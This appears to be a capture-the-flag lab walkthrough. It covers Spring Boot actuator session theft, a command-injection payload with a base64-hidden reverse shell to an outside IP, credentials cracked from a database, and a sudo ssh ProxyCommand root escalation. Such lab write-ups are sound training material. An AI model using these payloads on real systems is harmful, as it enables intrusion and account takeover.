IP: 10.129.229.88

![](<images/Pasted image 20261214182955.png>)

website:

![](<images/Pasted image 20261214184731.png>)


by itself the website doesnt have much so we move to fuzzing, one thing that will help us when fuzzing is knowing the backend. we can accomplish that by looking at the custom 404 pages in this case:

![](<images/Pasted image 20261214184915.png>)

we can then cross reference with 0xdf's website and find that the backend is spring-boot

this helps because in this case regular fuzzing doesnt get us anything interesting but seclist has a specific file for specific programming languages and it has a file for spring boot

![](<images/Pasted image 20261214185044.png>)


checking out the actuator endpoints we can take a look at /sessions and  we can find a user and cookie so we are now able to impersonate the user

![](<images/Pasted image 20261214185156.png>)




![](<images/Pasted image 20261214191010.png>)

we can see that the website has a built in script to execute a ssh connection


the username field is vulnerable to command injetion using {} separators we can run the following command to get a shell on the box

```http
host=10.10.17.137&username=;{echo,YmFzaCAtaSAgPiYgL2Rldi90Y3AvMTAuMTAuMTcuMTM3LzU1NTUgMD4mMSAK}|{base64,-d}|bash;kali
```



## Privesc

the shell lands as the user app in the directory inside the /app directory we can find a interesting jar file 

![](<images/Pasted image 20261214200426.png>)

we can download the file unzip it in our vm and its the 

doing a quick grep we can find the user and password for the postgress database in which we can find 2 bcrypt hashes and we can attempt to crack, one of them cracks to the following and with them we can ssh as josh into the box and we get user flag

josh:manchesterunited

![](<images/Pasted image 20261214202622.png>)


we get a quick win and see that josh can run ssh as sudo:

![](<images/Pasted image 20261214202719.png>)

we can take that information to GTFObins and see what we can do

with the help of GTFObins we can run the following command to elevate to root

```bash
sudo ssh -o ProxyCommand=';/bin/sh 0<&2 1>&2' x
```


and we get root and the flag


![](<images/Pasted image 20261214203101.png>)